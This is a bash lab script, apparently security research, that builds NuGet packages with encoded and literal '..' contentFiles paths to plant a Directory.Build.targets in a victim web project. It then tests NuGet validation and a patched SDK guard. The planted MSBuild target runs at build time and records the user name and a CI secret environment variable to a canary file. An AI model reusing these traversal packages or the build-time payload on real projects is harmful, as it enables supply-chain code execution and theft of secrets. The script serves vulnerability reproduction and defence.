#!/usr/bin/env bash
# E161 R5b -- narrow follow-up to the R5 run:
#  (1) the R5 SDK copy-sink guard patch had a harness defect (the closing </Project> was dropped);
#      patch it correctly and measure the copy-sink containment simulation (attack + control).
#  (2) test the literal '..' contentFiles entry that resolves INSIDE the package root (4 levels)
#      and the true escape (5 levels) -- a falsifier for "the encoding is required" and a valid
#      NU1402-positive control.
#  (3) run NuGet.Packaging ValidatePackageEntriesAsync on the encoded attack package, the
#      in-package literal-.. package and the true-escape literal package.
set -o pipefail
export DOTNET_CLI_TELEMETRY_OPTOUT=1 DOTNET_NOLOGO=1 DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1
export MSBUILDDISABLENODEREUSE=1 DOTNET_CLI_WORKLOAD_UPDATE_NOTIFY_DISABLE=1
DN="$HOME/e161-sdk/dotnet"
FIX="$(cd "$(dirname "$0")" && pwd)"
W=/tmp/e161-r5b
SDK=11.0.101
WEBROOT='contentFiles/any/any/wwwroot'
Z='%2525252e%2525252e/'
ZP='%25252e%25252e/'
export NUGET_PACKAGES="$W/nuget"
export DOTNET_CLI_HOME="$W/home"
rm -rf "$W"; mkdir -p "$W/feed" "$W/fx" "$W/nuget" "$W/home"
RES="$W/RESULTS.txt"; : > "$RES"
say() { echo "R5B|$*"; }
record() { echo "$*" >> "$RES"; }
sha() { sha256sum "$1" 2>/dev/null | cut -d' ' -f1; }
exists() { [ -e "$1" ] && echo yes || echo no; }

PAY="$W/fx/payload.targets"
cat > "$PAY" <<'X'
<Project>
  <Target Name="E161R5Canary" BeforeTargets="Build;CoreCompile">
    <WriteLinesToFile File="$(MSBuildThisFileDirectory)E161-R5-CANARY.txt"
      Lines="R5|CANARY|ran|project=$(MSBuildProjectFullPath)|user=$([System.Environment]::UserName)|utc=$([System.DateTime]::UtcNow.ToString('o'))|secret=$([System.Environment]::GetEnvironmentVariable('E161_CI_SECRET'))"
      Overwrite="true" />
  </Target>
</Project>
X
say "PAYLOAD|sha=$(sha "$PAY")|secret_env_len=${#E161_CI_SECRET}"

prep_root() {
  local root="$1"
  mkdir -p "$root"
  printf '{ "sdk": { "version": "%s", "rollForward": "disable" } }\n' "$SDK" > "$root/global.json"
  cat > "$root/NuGet.config" <<N
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="lab" value="$W/feed" /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
}
addref() {
  python3 - "$1" "$2" <<'PY'
import sys
p, refs = sys.argv[1], sys.argv[2]
s = open(p, encoding='utf-8-sig').read()
s = s.replace('</Project>', '  <ItemGroup>\n' + refs + '\n  </ItemGroup>\n\n</Project>')
open(p, 'w', encoding='utf-8').write(s)
PY
}
tpl_web() {
  local root="$1" refs="$2"
  prep_root "$root"
  ( cd "$root" && "$DN" new web -n Victim --no-restore >/dev/null 2>&1 )
  addref "$root/Victim/Victim.csproj" "$refs"
}
two_build() {
  local label="$1" proj="$2" proot="$3" cf="$4"; shift 4
  local rc1 rc2 pl cy psha
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n "$@" > "$proj/build1.log" 2>&1 ); rc1=$?
  pl=$(exists "$proot/Directory.Build.targets"); psha=$(sha "$proot/Directory.Build.targets")
  ( cd "$proj" && "$DN" build -nodeReuse:false -v:n "$@" > "$proj/build2.log" 2>&1 ); rc2=$?
  cy=$(exists "$cf")
  say "ARM|$label|build1_rc=$rc1|planted=$pl|plant_sha=$psha|build2_rc=$rc2|canary=$cy"
  record "ARM|$label|build1_rc=$rc1|planted=$pl|plant_sha=$psha|build2_rc=$rc2|canary=$cy"
  [ "$cy" = yes ] && say "CANARYLINE|$label|$(sed -E 's/\|secret=.*/|secret=<redacted>/' "$cf" | head -1)"
  if [ "$rc1" != 0 ]; then
    grep -h -i -e "error " -e "error:" "$proj/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/R5B|ERR1|$label|/"
  fi
  if [ "$rc2" != 0 ]; then
    grep -h -i -e "error " -e "error:" "$proj/build2.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed "s/^/R5B|ERR2|$label|/"
  fi
}

say "RUN|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)|host=$(uname -srm)"
"$DN" --list-sdks

python3 "$FIX/../e161-r5/mkpkg5.py" "$W/feed/Lab.R5bWebAtk.1.0.0.nupkg" Lab.R5bWebAtk 1.0.0 true Content \
  "$WEBROOT/${Z}${Z}${Z}${Z}Directory.Build.targets=$PAY" \
  "$WEBROOT/${ZP}${ZP}${ZP}${ZP}Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/../e161-r5/mkpkg5.py" "$W/feed/Lab.R5bWebCtl.1.0.0.nupkg" Lab.R5bWebCtl 1.0.0 true Content \
  "$WEBROOT/u/u/u/u/Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/../e161-r5/mkpkg5.py" "$W/feed/Lab.R5bWebLit4.1.0.0.nupkg" Lab.R5bWebLit4 1.0.0 true Content \
  "$WEBROOT/../../../../Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
python3 "$FIX/../e161-r5/mkpkg5.py" "$W/feed/Lab.R5bWebLit5.1.0.0.nupkg" Lab.R5bWebLit5 1.0.0 true Content \
  "$WEBROOT/../../../../../Directory.Build.targets=$PAY" \
  "Directory.Build.targets=$PAY" >/dev/null
say "PACKAGES|count=$(ls "$W/feed" | wc -l)"

# ------------------------------------------------------------------ P3 validator
echo "### R5b P3V -- NuGet.Packaging entry validation"
V="$W/p3"; mkdir -p "$V"
cat > "$V/P3.csproj" <<'C'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup><OutputType>Exe</OutputType><TargetFramework>net11.0</TargetFramework><ImplicitUsings>enable</ImplicitUsings><Nullable>enable</Nullable></PropertyGroup>
  <ItemGroup><PackageReference Include="NuGet.Packaging" Version="8.0.1" /></ItemGroup>
</Project>
C
cat > "$V/Program.cs" <<'CS'
using NuGet.Packaging;
foreach (var path in args)
{
    var name = Path.GetFileName(path);
    try
    {
        using var stream = File.OpenRead(path);
        using var reader = new PackageArchiveReader(stream, leaveStreamOpen: false);
        await reader.ValidatePackageEntriesAsync(CancellationToken.None);
        Console.WriteLine($"R5B|P3VALIDATOR|ACCEPT|{name}");
    }
    catch (Exception ex)
    {
        Console.WriteLine($"R5B|P3VALIDATOR|REJECT|{name}|{ex.GetType().Name}|{ex.Message.Replace(Environment.NewLine, " ").Replace('\r', ' ')}");
    }
}
CS
cat > "$V/NuGet.config" <<'N'
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" /></packageSources></configuration>
N
( cd "$V" && "$DN" build -nodeReuse:false -v:q > "$V/build.log" 2>&1 ); vrc=$?
say "P3V|build_rc=$vrc"
if [ "$vrc" = 0 ]; then
  ( cd "$V" && "$DN" run --no-build -- "$W/feed/Lab.R5bWebAtk.1.0.0.nupkg" "$W/feed/Lab.R5bWebLit4.1.0.0.nupkg" "$W/feed/Lab.R5bWebLit5.1.0.0.nupkg" > "$V/run.log" 2>&1 )
  grep '^R5B|P3VALIDATOR' "$V/run.log" | head -10
  record "P3V|$(tr '\n' ';' < "$V/run.log" | head -c 600)"
fi

# ------------------------------------------------------------------ genuine NU1402 control: 5-level literal escape
echo "### R5b ARM W1-LIT5 -- literal '..' escape (5 levels from contentFiles/wwwroot -> outside package root)"
R="$W/lit5"; tpl_web "$R" '<PackageReference Include="Lab.R5bWebLit5" Version="1.0.0" />'
( cd "$R/Victim" && "$DN" restore > "$R/Victim/restore.log" 2>&1 ); lrc=$?
say "ARM|W1-LIT5|restore_rc=$lrc|nu1402=$(grep -c -i 'NU1402' "$R/Victim/restore.log" 2>/dev/null || true)|planted=$(exists "$R/Victim/Directory.Build.targets")"
record "ARM|W1-LIT5|restore_rc=$lrc|nu1402=$(grep -c -i 'NU1402' "$R/Victim/restore.log" 2>/dev/null || true)|planted=$(exists "$R/Victim/Directory.Build.targets")"
grep -h -i -e "NU1402" -e "unsafe for extraction" "$R/Victim/restore.log" 2>/dev/null | sed 's/^ *//' | head -2 | sed 's/^/R5B|LIT5|/'

# ------------------------------------------------------------------ literal 4-level (in-package) entry: build test
echo "### R5b ARM W1-LIT4 -- literal '..' entry that resolves to the package root (not an escape); build test"
R="$W/lit4"; tpl_web "$R" '<PackageReference Include="Lab.R5bWebLit4" Version="1.0.0" />'
two_build "W1-LIT4" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"

# ------------------------------------------------------------------ repaired SDK copy-sink guard (fixed patch)
echo "### R5b REPAIR -- fixed SDK copy-sink containment simulation"
SDKT=$(find "$HOME/e161-sdk" -path "*Sdks/Microsoft.NET.Sdk.StaticWebAssets/targets/Microsoft.NET.Sdk.StaticWebAssets.targets" 2>/dev/null | head -1)
say "REPAIR|sdk_targets=$SDKT"
if [ -n "$SDKT" ] && [ -f "$SDKT" ]; then
  cp "$SDKT" "$SDKT.r5borig"
  python3 - "$SDKT" <<'PY'
import sys
p = sys.argv[1]
s = open(p, encoding='utf-8-sig').read()
guard = '''
  <Target Name="_E161R5ContainCopy" AfterTargets="_SplitStaticWebAssetsByCopyOptions" BeforeTargets="_BuildCopyStaticWebAssetsPreserveNewest;_BuildCopyStaticWebAssetsAlways;_BuildCopyStaticWebAssetsIfDifferent">
    <Error Condition="'%(_BuildStaticWebAssetsPreserveNewest.TargetPath)' != '' and $([System.String]::Copy('%(_BuildStaticWebAssetsPreserveNewest.TargetPath)').Contains('..'))" Text="R5B|GUARD|blocked preserve-newest: %(_BuildStaticWebAssetsPreserveNewest.TargetPath)" />
    <Error Condition="'%(_BuildStaticWebAssetsCopyAlways.TargetPath)' != '' and $([System.String]::Copy('%(_BuildStaticWebAssetsCopyAlways.TargetPath)').Contains('..'))" Text="R5B|GUARD|blocked copy-always: %(_BuildStaticWebAssetsCopyAlways.TargetPath)" />
    <Error Condition="'%(_BuildStaticWebAssetsIfDifferent.TargetPath)' != '' and $([System.String]::Copy('%(_BuildStaticWebAssetsIfDifferent.TargetPath)').Contains('..'))" Text="R5B|GUARD|blocked if-different: %(_BuildStaticWebAssetsIfDifferent.TargetPath)" />
  </Target>
'''
head, sep, tail = s.rpartition('</Project>')
if not sep:
    print('NO_PROJECT_CLOSE'); sys.exit(1)
open(p, 'w', encoding='utf-8').write(head + guard + sep + tail)
import xml.etree.ElementTree as ET
try:
    ET.parse(p)
except Exception as e:
    open(p, 'w', encoding='utf-8-sig').write(s)
    print('XML_FAIL', e)
    sys.exit(1)
print('PATCHED')
PY
  PATCH_OK=no; [ $? = 0 ] && PATCH_OK=yes
  say "REPAIR|sdk_patch=$PATCH_OK"
  R="$W/repairatk"; tpl_web "$R" '<PackageReference Include="Lab.R5bWebAtk" Version="1.0.0" />'
  two_build "W1-REPAIR" "$R/Victim" "$R/Victim" "$R/Victim/E161-R5-CANARY.txt"
  grep -h "R5B|GUARD" "$R/Victim/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed 's/^/R5B|GUARDERR|W1-REPAIR|/'
  R2="$W/repairctl"; tpl_web "$R2" '<PackageReference Include="Lab.R5bWebCtl" Version="1.0.0" />'
  two_build "W1-REPAIRCTL" "$R2/Victim" "$R2/Victim" "$R2/Victim/E161-R5-CANARY.txt"
  grep -h "R5B|GUARD" "$R2/Victim/build1.log" 2>/dev/null | sed 's/^ *//' | head -3 | sed 's/^/R5B|GUARDERR|W1-REPAIRCTL|/'
  [ -f "$SDKT.r5borig" ] && mv "$SDKT.r5borig" "$SDKT"
  say "REPAIR|sdk_targets_restored=$([ -f "$SDKT.r5borig" ] && echo no || echo yes)"
else
  say "REPAIR|SKIPPED|no-sdk-targets"
fi

echo "### R5b SUMMARY"
while IFS= read -r line; do say "SUMMARY|$line"; done < "$RES"
say "DONE|utc=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
exit 0
